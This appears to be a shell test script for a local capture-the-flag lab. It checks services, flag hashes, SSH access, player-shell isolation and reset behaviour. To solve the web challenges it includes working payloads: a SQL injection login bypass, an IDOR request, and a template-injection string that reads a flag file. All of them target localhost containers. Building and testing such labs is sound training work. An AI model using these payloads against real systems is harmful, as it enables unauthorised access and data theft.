#!/bin/sh
set -e
cd "$(dirname "$0")/.."

fail() { echo "FAIL: $1"; exit 1; }
ok() { echo "OK: $1"; }

grepflag() { tr -d '\r\n' | grep -oE 'TCI\{[^}]+\}' | head -n1; }

hashof() { printf '%s' "$1" | sha256sum | cut -d' ' -f1; }

HASHES=$(docker compose exec -T ctf-platform cat /hashes/flags.env 2>/dev/null) \
  || fail "platform /hashes/flags.env not readable"
[ -n "$HASHES" ] || fail "no flag hashes on the platform"

get_hash() {
  echo "$HASHES" | grep "^FLAG_$1_HASH=" | cut -d= -f2 | tr -d '\r\n'
}

# Verify a found flag against the stored hash WITHOUT printing the flag.
check_flag() {
  label=$1; upper=$2; found=$3
  [ -n "$found" ] || fail "$label: no flag obtained"
  exp=$(get_hash "$upper")
  [ -n "$exp" ] || fail "$label: missing hash for $upper"
  [ "$(hashof "$found")" = "$exp" ] || fail "$label: flag hash mismatch"
  ok "$label: flag hash matches"
}

echo "== 1. Reachability =="
curl -fsS --max-time 10 http://localhost:8080/ >/dev/null 2>&1 && ok "platform http://localhost:8080" || fail "platform not reachable"
curl -fsS --max-time 10 http://localhost:8001/ >/dev/null 2>&1 && ok "web01 http://localhost:8001" || fail "web01 not reachable"
curl -fsS --max-time 10 http://localhost:8002/ >/dev/null 2>&1 && ok "web02 http://localhost:8002" || fail "web02 not reachable"
curl -fsS --max-time 10 http://localhost:8003/ >/dev/null 2>&1 && ok "web03 http://localhost:8003" || fail "web03 not reachable"

echo "== 2. Web exploits =="

# web01: SQLi bypass
curl -fsS --max-time 10 -c /tmp/tci_w1.jar \
  --data-urlencode "username=' OR 1=1 -- " --data-urlencode "password=x" \
  http://localhost:8001/login -o /dev/null
FOUND=$(curl -fsS --max-time 10 -b /tmp/tci_w1.jar \
  http://localhost:8001/dashboard | grepflag)
check_flag "web01" WEB01 "$FOUND"

# web02: IDOR
curl -fsS --max-time 10 -c /tmp/tci_w2.jar \
  --data-urlencode "username=alice" --data-urlencode "password=Password123!" \
  http://localhost:8002/login -o /dev/null
FOUND=$(curl -fsS --max-time 10 -b /tmp/tci_w2.jar \
  "http://localhost:8002/notes?user_id=2" | grepflag)
check_flag "web02" WEB02 "$FOUND"

# web03: upload -> template injection
printf '%s' "{{ self.__init__.__globals__['__builtins__']['open']('/app/flag.txt').read() }}" > /tmp/tci_payload.txt
curl -fsS --max-time 10 -F "file=@/tmp/tci_payload.txt;filename=notes.txt" \
  http://localhost:8003/upload -o /dev/null
FOUND=$(curl -fsS --max-time 10 http://localhost:8003/report/notes.txt | grepflag)
check_flag "web03" WEB03 "$FOUND"

echo "== 3. Flag checker =="
submit() { curl -fsS --max-time 10 -H 'Content-Type: application/json' \
  -d "{\"challenge_id\":\"$1\",\"flag\":\"$2\"}" http://localhost:8080/api/submit; }

R=$(submit web01 "$FOUND")
echo "$R" | grep -q '"result":"Correct"' || fail "correct flag rejected: $R"
ok "correct flag accepted"

R=$(submit web01 "TCI{definitely-wrong}")
echo "$R" | grep -q '"result":"Wrong"' || fail "wrong flag accepted: $R"
ok "wrong flag rejected"

R=$(submit web03 "TCI{does-not-exist}")
echo "$R" | grep -q '"result":"Wrong"' || fail "unknown challenge leak: $R"
ok "unknown/partial flags rejected without feedback"

echo "== 4. Linux flags (hashes + perms, nothing printed) =="
LINUX01_FLAG=$(docker compose exec -T linux01 cat /home/alice/flag.txt | tr -d '\r\n')
check_flag "linux01" LINUX01 "$LINUX01_FLAG"
LINUX02_FLAG=$(docker compose exec -T linux02 cat /root/flag.txt | tr -d '\r\n')
check_flag "linux02" LINUX02 "$LINUX02_FLAG"
LINUX03_FLAG=$(docker compose exec -T linux03 cat /root/flag.txt | tr -d '\r\n')
check_flag "linux03" LINUX03 "$LINUX03_FLAG"

perms=$(docker compose exec -T linux01 stat -c '%U:%G %a' /home/alice/flag.txt 2>/dev/null)
echo "$perms" | grep -q '^alice:alice 600$' || fail "linux01: bad flag perms '$perms' (want alice:alice 600)"
ok "linux01 flag perms (alice:alice 600)"

echo "== 5. Linux SSH (player, password, host port) =="
command -v sshpass >/dev/null 2>&1 || fail "sshpass not installed on host (needed for player SSH test)"
ssh_cmd() {
  sshpass -p playerctf! ssh -p "$1" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o ConnectTimeout=10 -o LogLevel=ERROR player@localhost "$2"
}
for spec in "2221 linux01" "2222 linux02" "2223 linux03"; do
  port=${spec%% *}; svc=${spec#* }
  out=$(ssh_cmd "$port" 'id' 2>/dev/null) || fail "$svc: player SSH failed"
  echo "$out" | grep -q 'uid=' || fail "$svc: player login did not return an identity"
  ok "$svc SSH player@localhost:$port"
done

echo "== 6. Terminal isolation (player shell cannot reach other services) =="
for svc in linux01 linux02 linux03; do
  if docker compose exec -T "$svc" su player -c \
      'wget -q -O- --timeout=3 http://ctf-platform:8080/ >/dev/null 2>&1'; then
    fail "$svc: player can reach the platform"
  else
    ok "$svc: player cannot reach the platform"
  fi
  if docker compose exec -T "$svc" su player -c \
      'wget -q -O- --timeout=3 http://web01:8001/ >/dev/null 2>&1'; then
    fail "$svc: player can reach other challenges"
  else
    ok "$svc: player cannot reach other challenges"
  fi
done

echo "== 7. Auto-reset on solve (linux01) =="
ssh_cmd 2221 'touch /home/player/.marker_del_me' >/dev/null 2>&1 || fail "linux01: could not create marker"
R=$(submit linux01 "$LINUX01_FLAG")
echo "$R" | grep -q '"result":"Correct"' || fail "linux01 correct flag rejected: $R"
cleaned=no
i=0
while [ "$cleaned" = "no" ] && [ "$i" -lt 15 ]; do
  i=$((i + 1))
  out=$(ssh_cmd 2221 'test ! -e /home/player/.marker_del_me && echo CLEAN' 2>/dev/null || true)
  case "$out" in *CLEAN*) cleaned=yes;; esac
  [ "$cleaned" = "yes" ] || sleep 1
done
[ "$cleaned" = "yes" ] || fail "linux01: player home not cleaned by auto-reset"
ok "linux01 auto-reset on solve wiped the player home"
LINUX01_FLAG=$(docker compose exec -T linux01 cat /home/alice/flag.txt | tr -d '\r\n')
check_flag "linux01-after-auto-reset" LINUX01 "$LINUX01_FLAG"

echo "== 8. Manual reset button (linux03, cron task restored) =="
ssh_cmd 2223 'echo "# tampered" >> /opt/scripts/backup.sh' >/dev/null 2>&1 || fail "linux03: could not tamper backup.sh"
R=$(curl -fsS --max-time 60 -X POST http://localhost:8080/api/reset/linux03) \
  || fail "linux03 reset API call failed"
echo "$R" | grep -q '"ok":true' || fail "linux03 reset did not succeed: $R"
if docker compose exec -T linux03 grep -q tampered /opt/scripts/backup.sh 2>/dev/null; then
  fail "linux03: backup.sh not restored by reset"
fi
ok "linux03 manual reset restored backup.sh from pristine"
LINUX03_FLAG=$(docker compose exec -T linux03 cat /root/flag.txt | tr -d '\r\n')
check_flag "linux03-after-reset" LINUX03 "$LINUX03_FLAG"

echo
echo "ALL TESTS PASSED"
